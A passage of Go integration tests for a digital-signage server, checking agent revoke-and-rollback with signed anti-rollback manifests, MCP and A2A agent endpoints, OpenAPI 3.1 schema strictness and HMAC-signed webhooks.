	man1, err := protocol.VerifyManifestHybrid(env1, pinnedBundle, pqc.VerifyOptions{
		MinCryptoProfile: pqc.ProfileHybridV2,
		LastAcceptedSeq:  0,
	})
	if err != nil {
		t.Fatalf("VerifyManifestHybrid baseline failed: %v", err)
	}
	seq1 := env1.EnvelopeV2.SequenceNumber
	if len(man1.Playlists) == 0 || man1.Playlists[0].Items[0].MediaID != mediaHuman.ID {
		t.Fatalf("expected baseline human media %s in manifest, got %+v", mediaHuman.ID, man1.Playlists)
	}

	// 2. Create agent with controlled auto_publish on armored template + tag:promo-cassa
	agRec := doJSON(t, h, http.MethodPost, "/api/v1/agents", adminToken, map[string]any{
		"name":                 "CSV Price Sync Agent",
		"allowed_scopes":       []string{"read:devices", "draft:playlists", "draft:slides", "palinsesto:write", "palinsesto:publish"},
		"allowed_device_tags":  []string{"tag:promo-cassa"},
		"allowed_template_ids": []string{tpl.ID},
		"publish_mode":         "auto_publish",
	})
	var agResp struct {
		Agent struct{ ID string `json:"id"` } `json:"agent"`
		Token string                         `json:"token"`
	}
	_ = json.Unmarshal(agRec.Body.Bytes(), &agResp)

	// Agent auto-publishes an update to the armored playlist
	pubRec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", agResp.Token, map[string]any{
		"action": "update_playlist",
		"payload": map[string]any{
			"intent_reason": "Automated CSV price refresh on armored template",
			"playlist_id":   pl.ID,
			"items":         []map[string]any{{"id": "agent-1", "media_id": mediaAgent.ID, "type": "image", "duration_ms": 5000}},
		},
	})
	if pubRec.Code != http.StatusOK || !strings.Contains(pubRec.Body.String(), `"committed"`) {
		t.Fatalf("expected auto_publish committed, got %d %s", pubRec.Code, pubRec.Body.String())
	}

	// Agent also creates a pending draft (slide not tied to armored template -> pending_approval)
	pendRec := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", agResp.Token, map[string]any{
		"action": "create_slide",
		"payload": map[string]any{
			"intent_reason":   "Pending promotional slide awaiting human approval",
			"title":           "Pending Promo",
			"template_preset": "promo_card",
			"headline":        "PENDING OFFER",
			"target_tags":     []string{"tag:promo-cassa"},
		},
	})
	if pendRec.Code != http.StatusAccepted {
		t.Fatalf("expected 202 pending draft, got %d %s", pendRec.Code, pendRec.Body.String())
	}

	// Player fetches agent-modified PQC manifest (seq2 > seq1)
	env2 := fetchSignedDeviceManifest(t, h, dev.ID, plyKP.EdPriv)
	man2, err := protocol.VerifyManifestHybrid(env2, pinnedBundle, pqc.VerifyOptions{
		MinCryptoProfile: pqc.ProfileHybridV2,
		LastAcceptedSeq:  seq1,
	})
	if err != nil {
		t.Fatalf("VerifyManifestHybrid agent state failed: %v", err)
	}
	seq2 := env2.EnvelopeV2.SequenceNumber
	if seq2 <= seq1 || man2.Playlists[0].Items[0].MediaID != mediaAgent.ID {
		t.Fatalf("expected agent media %s at seq > %d, got seq=%d media=%s", mediaAgent.ID, seq1, seq2, man2.Playlists[0].Items[0].MediaID)
	}

	// 3. Admin invokes 1-Click "Revoke & Rollback Agent"
	rbRec := doJSON(t, h, http.MethodPost, "/api/v1/agents/"+agResp.Agent.ID+"/revoke-and-rollback", adminToken, map[string]any{})
	if rbRec.Code != http.StatusOK {
		t.Fatalf("revoke-and-rollback failed: %d %s", rbRec.Code, rbRec.Body.String())
	}
	var rbResp struct {
		DeletedPendingDrafts           int    `json:"deleted_pending_drafts"`
		RolledBackChangesets           int    `json:"rolled_back_changesets"`
		RestoredManifestSequenceNumber uint64 `json:"restored_manifest_sequence_number"`
		CryptoProfile                  string `json:"crypto_profile"`
	}
	_ = json.Unmarshal(rbRec.Body.Bytes(), &rbResp)
	if rbResp.DeletedPendingDrafts < 1 || rbResp.RolledBackChangesets < 1 || rbResp.RestoredManifestSequenceNumber <= seq2 || rbResp.CryptoProfile != pqc.ProfileHybridV2 {
		t.Fatalf("unexpected revoke-and-rollback result: %+v (seq2=%d)", rbResp, seq2)
	}

	// 4. Verify agent token is revoked (401), pending approvals deleted, and player receives restored HUMAN manifest with PQC Ed25519+ML-DSA-65 at seq3 > seq2
	afterRevoke := doSignedAgentGET(h, "/api/v1/agent/devices", agResp.Token)
	if afterRevoke.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 for revoked agent token, got %d", afterRevoke.Code)
	}
	approvals, _ := repo.ListApprovalRequests(ctx, wsModel.ID)
	for _, a := range approvals {
		if a.Status == "pending_approval" {
			t.Fatalf("expected all pending agent drafts/approvals deleted, found %+v", a)
		}
	}
	env3 := fetchSignedDeviceManifest(t, h, dev.ID, plyKP.EdPriv)
	man3, err := protocol.VerifyManifestHybrid(env3, pinnedBundle, pqc.VerifyOptions{
		MinCryptoProfile: pqc.ProfileHybridV2,
		LastAcceptedSeq:  seq2,
	})
	if err != nil {
		t.Fatalf("VerifyManifestHybrid restored human manifest failed: %v", err)
	}
	if env3.EnvelopeV2.SequenceNumber <= seq2 {
		t.Fatalf("expected anti-rollback monotonic sequence_number > %d, got %d", seq2, env3.EnvelopeV2.SequenceNumber)
	}
	if len(man3.Playlists) == 0 || man3.Playlists[0].Items[0].MediaID != mediaHuman.ID {
		t.Fatalf("expected restored human baseline media %s, got %+v", mediaHuman.ID, man3.Playlists)
	}
}

// TestV254MCPResourcesA2AAsyncOpenAPI31AndSignedWebhooks verifies §2.1, §2.2, §2.4 & §4:
// - 4 read-only MCP resources (capabilities, plugins/catalog, schedule, proof-of-play/summary) + capability mismatch check
// - A2A Agent Card (/.well-known/agent.json) + async state transitions (submitted -> working -> input-required -> completed)
// - OpenAPI 3.1 strict spec (/api/v1/openapi.json) with zero broken $refs & additionalProperties:false
// - HMAC-SHA256 signed event webhooks (device.offline, draft.awaiting_approval, weather_trigger.fired).
func TestV254MCPResourcesA2AAsyncOpenAPI31AndSignedWebhooks(t *testing.T) {
	srv, repo, wsModel := newTestServerInstance(t)
	h := srv.Handler()
	adminToken := setupAdminToken(t, h)
	ctx := context.Background()

	var mu sync.Mutex
	var deliveries []capturedWebhookDelivery
	srv.Notifier().SetHTTPClient(&http.Client{
		Transport: mockRoundTripFunc(func(req *http.Request) (*http.Response, error) {
			b, _ := io.ReadAll(req.Body)
			mu.Lock()
			deliveries = append(deliveries, capturedWebhookDelivery{
				URL:       req.URL.String(),
				Event:     req.Header.Get("X-WhySignage-Event"),
				Timestamp: req.Header.Get("X-WhySignage-Timestamp"),
				Signature: req.Header.Get("X-WhySignage-Signature"),
				Body:      b,
			})
			mu.Unlock()
			return &http.Response{StatusCode: http.StatusOK, Body: io.NopCloser(strings.NewReader("ok")), Header: make(http.Header)}, nil
		}),
	})

	whKey := "webhook-hmac-signing-key-events-v254" //gitleaks:allow
	_ = doJSON(t, h, http.MethodPost, "/api/v1/webhooks", adminToken, map[string]any{
		"name":   "Event Bus Hook",
		"url":    "https://198.51.100.20/whysignage",
		"events": []string{"device.offline", "draft.awaiting_approval", "weather_trigger.fired"},
		"secret": whKey,
	})

	// Seed Smart TV Tizen device (rtsp_native=false, max_concurrent_videos=1)
	grp := &db.DeviceGroup{WorkspaceID: wsModel.ID, Name: "TVs", ApprovalPolicy: "none"}
	_ = repo.CreateGroup(ctx, grp)
	pub, _, _ := wscrypto.GenerateEd25519KeyPair()
	_, xPub, _ := wscrypto.GenerateX25519KeyPair()
	tizenDev := &db.Device{
		WorkspaceID:   wsModel.ID,
		Name:          "Samsung Tizen Lobby",
		Hostname:      "tizen-lobby",
		OSType:        "tizen",
		Resolution:    "1920x1080",
		AppVersion:    "2.54.0",
		PairingStatus: "approved",
		GroupID:       grp.ID,
		PubEd25519:    wscrypto.EncodeBase64(pub),
		PubX25519:     wscrypto.EncodeBase64(xPub.Bytes()),
		Status:        "online",
		LastHeartbeat: time.Now().UTC().Add(-10 * time.Minute).Format(time.RFC3339),
	}
	_ = repo.UpsertPendingDevice(ctx, tizenDev)

	pl := &db.Playlist{WorkspaceID: wsModel.ID, Name: "TV Loop", Items: []protocol.PlaylistItemSpec{}}
	_ = repo.SavePlaylist(ctx, pl)
	tpl := &db.Template{
		WorkspaceID: wsModel.ID, Name: "TV Layout", Width: 1920, Height: 1080,
		Zones: []protocol.ZoneSpec{{ID: "z-tv", Name: "TV", X: 0, Y: 0, W: 1, H: 1, PlaylistID: pl.ID}},
	}
	_ = repo.SaveTemplate(ctx, tpl)
	_ = repo.UpdateDeviceAssignment(ctx, tizenDev.ID, tizenDev.Name, grp.ID, tpl.ID)

	_ = repo.InsertProofOfPlayBatch(ctx, wsModel.ID, []protocol.ProofOfPlayRecord{
		{DeviceID: tizenDev.ID, ZoneID: "z-tv", MediaID: "m-1", Filename: "spot.mp4", StartedAtUTC: time.Now().UTC().Add(-time.Minute).Format(time.RFC3339), EndedAtUTC: time.Now().UTC().Format(time.RFC3339), PlayedMs: 15000},
	})

	agRec := doJSON(t, h, http.MethodPost, "/api/v1/agents", adminToken, map[string]any{
		"name":           "Orchestrator Agent",
		"allowed_scopes": []string{"read:devices", "read:capabilities", "read:schedules", "read:plugins", "read:analytics", "draft:slides", "draft:playlists"},
		"publish_mode":   "draft_only",
	})
	var agResp struct{ Token string `json:"token"` }
	_ = json.Unmarshal(agRec.Body.Bytes(), &agResp)

	// 1. Read all 4 new MCP resources
	uris := []struct {
		uri      string
		contains string
	}{
		{"whysignage://devices/" + tizenDev.ID + "/capabilities", `"rtsp_native":false`},
		{"whysignage://plugins/catalog", `"easy_mode_schema"`},
		{"whysignage://devices/" + tizenDev.ID + "/schedule", `"assigned_template"`},
		{"whysignage://analytics/proof-of-play/summary", `"total_played_ms":15000`},
	}
	for _, tc := range uris {
		rr := doAgentRPC(t, h, "/api/v1/mcp", agResp.Token, "", "", "", map[string]any{
			"jsonrpc": "2.0", "id": 1, "method": "resources/read",
			"params": map[string]any{"uri": tc.uri},
		})
		var resEnv struct {
			Result struct {
				Contents []struct {
					Text string `json:"text"`
				} `json:"contents"`
			} `json:"result"`
		}
		_ = json.Unmarshal(rr.Body.Bytes(), &resEnv)
		if rr.Code != http.StatusOK || len(resEnv.Result.Contents) == 0 || !strings.Contains(resEnv.Result.Contents[0].Text, tc.contains) {
			t.Fatalf("MCP resource %s missing %s: %d %s", tc.uri, tc.contains, rr.Code, rr.Body.String())
		}
	}

	// Verify Smart TV capability mismatch check rejects RTSP on Tizen (rtsp_native=false)
	rtspFail := doJSON(t, h, http.MethodPost, "/api/v1/agent/drafts", agResp.Token, map[string]any{
		"action": "update_playlist",
		"payload": map[string]any{
			"intent_reason": "Try scheduling RTSP stream on Tizen Smart TV",
			"playlist_id":   pl.ID,
			"items":         []map[string]any{{"id": "cam1", "type": "rtsp", "url": "rtsp://camera.local/stream", "duration_ms": 10000}},
		},
	})
	if rtspFail.Code != http.StatusUnprocessableEntity || !strings.Contains(rtspFail.Body.String(), "capability_mismatch") {
		t.Fatalf("expected 422 capability_mismatch for RTSP on Tizen, got %d %s", rtspFail.Code, rtspFail.Body.String())
	}

	// 2. A2A Agent Card (/.well-known/agent.json) + Async task lifecycle
	cardRec := doJSON(t, h, http.MethodGet, "/.well-known/agent.json", "", nil)
	if cardRec.Code != http.StatusOK || !strings.Contains(cardRec.Body.String(), `"draft_only"`) || !strings.Contains(cardRec.Body.String(), `/api/v1/oauth/token`) {
		t.Fatalf("unexpected /.well-known/agent.json: %d %s", cardRec.Code, cardRec.Body.String())
	}
	a2aAsync := doAgentRPC(t, h, "/api/v1/a2a", agResp.Token, "", "", "", map[string]any{
		"jsonrpc": "2.0", "id": "async1", "method": "tasks/send",
		"params": map[string]any{
			"id":    "task-rain-promo",
			"async": true,
			"message": map[string]any{
				"role": "user",
				"parts": []map[string]any{{
					"type": "data",
					"data": map[string]any{
						"action":          "create_slide",
						"intent_reason":   "Prepare rainy weekend promo for store displays",
						"title":           "Rainy Promo",
						"template_preset": "promo_card",
						"headline":        "OMBRELLI IN OFFERTA",
					},
				}},
			},
		},
	})
	if a2aAsync.Code != http.StatusOK || !strings.Contains(a2aAsync.Body.String(), `"submitted"`) {
		t.Fatalf("expected async A2A task submitted, got %d %s", a2aAsync.Code, a2aAsync.Body.String())
	}
	// Poll tasks/get until input-required (awaiting human approval)
	var taskState string
	for i := 0; i < 20; i++ {
		getRec := doAgentRPC(t, h, "/api/v1/a2a", agResp.Token, "", "", "", map[string]any{
			"jsonrpc": "2.0", "id": "get1", "method": "tasks/get", "params": map[string]any{"id": "task-rain-promo"},
		})
		if strings.Contains(getRec.Body.String(), `"input-required"`) {
			taskState = "input-required"
			if !strings.Contains(getRec.Body.String(), `"working"`) {
				t.Fatalf("expected status_history containing submitted->working->input-required, got %s", getRec.Body.String())
			}
			break
		}
		time.Sleep(25 * time.Millisecond)
	}
	if taskState != "input-required" {
		t.Fatalf("async A2A task did not reach input-required state")
	}

	// 3. OpenAPI 3.1 strict schema validation
	specRec := doJSON(t, h, http.MethodGet, "/api/v1/openapi.json", "", nil)
	if specRec.Code != http.StatusOK {
		t.Fatalf("GET /api/v1/openapi.json failed: %d", specRec.Code)
	}
	var spec map[string]any
	if err := json.Unmarshal(specRec.Body.Bytes(), &spec); err != nil {
		t.Fatalf("invalid OpenAPI JSON: %v", err)
	}
	if spec["openapi"] != "3.1.0" {
		t.Fatalf("expected openapi 3.1.0, got %v", spec["openapi"])
	}
	if spec["jsonSchemaDialect"] != "https://json-schema.org/draft/2020-12/schema" {
		t.Fatalf("expected JSON Schema 2020-12 dialect, got %v", spec["jsonSchemaDialect"])
	}
	// Verify every $ref resolves inside components.schemas and every write schema has additionalProperties: false
	comps := spec["components"].(map[string]any)
	schemas := comps["schemas"].(map[string]any)
	for _, writeSchema := range []string{"CreateSlidePayload", "UpdatePlaylistPayload", "AssignPluginPayload", "AgentDraftRequest", "OAuthTokenRequest"} {
		sc, ok := schemas[writeSchema].(map[string]any)
		if !ok || sc["additionalProperties"] != false {
			t.Fatalf("expected strict additionalProperties=false on schema %s", writeSchema)
		}
	}
	var checkRefs func(v any)
	checkRefs = func(v any) {
		switch tv := v.(type) {
		case map[string]any:
			if ref, ok := tv["$ref"].(string); ok {
				name := strings.TrimPrefix(ref, "#/components/schemas/")
				if _, exists := schemas[name]; !exists {
					t.Fatalf("dangling OpenAPI $ref: %s", ref)
				}
			}
			for _, child := range tv {
				checkRefs(child)
			}
		case []any:
			for _, child := range tv {
				checkRefs(child)
			}
		}
	}
	checkRefs(spec)

	// 4. Signed Event Webhooks: device.offline & weather_trigger.fired (& draft.awaiting_approval already emitted above)
	_ = repo.UpdateDeviceStatus(ctx, tizenDev.ID, "online", "{}")
	time.Sleep(20 * time.Millisecond)
	sched := workers.NewScheduler(repo, nil, nil)
	sched.SetNotifier(srv.Notifier())
	sched.SetOfflineThreshold(5 * time.Millisecond)
	sched.CheckOfflineDevicesAll(ctx)

	wtRec := doJSON(t, h, http.MethodPost, "/api/v1/ops/weather-triggers", adminToken, map[string]any{
		"name":     "Rain Promo Trigger",
		"logic_op": "AND",
		"activate_conditions": []map[string]any{
			{"metric": "condition", "operator": "eq", "text": "rain"},
		},
	})
	if wtRec.Code != http.StatusCreated {
		t.Fatalf("create weather trigger failed: %d %s", wtRec.Code, wtRec.Body.String())
	}
	evalRec := doJSON(t, h, http.MethodPost, "/api/v1/ops/weather-triggers/evaluate", adminToken, map[string]any{
		"snapshot_override": map[string]any{"temp_c": 14.0, "condition": "heavy rain"},
	})
	if evalRec.Code != http.StatusOK {
		t.Fatalf("evaluate weather trigger failed: %d %s", evalRec.Code, evalRec.Body.String())
	}

	time.Sleep(100 * time.Millisecond)
	mu.Lock()
	seenEvents := map[string]bool{}
	for _, d := range deliveries {
		mac := hmac.New(sha256.New, []byte(whKey))
		_, _ = mac.Write([]byte(d.Timestamp + "." + string(d.Body)))
		wantSig := "sha256=" + hex.EncodeToString(mac.Sum(nil))
		if d.Signature != wantSig {
			t.Fatalf("event %s invalid HMAC signature: got=%q want=%q", d.Event, d.Signature, wantSig)
		}
		seenEvents[d.Event] = true
	}
	mu.Unlock()
	for _, ev := range []string{"device.offline", "draft.awaiting_approval", "weather_trigger.fired"} {
		if !seenEvents[ev] {
			t.Fatalf("expected signed HMAC-SHA256 webhook event %q, got %+v", ev, seenEvents)
		}
	}
}
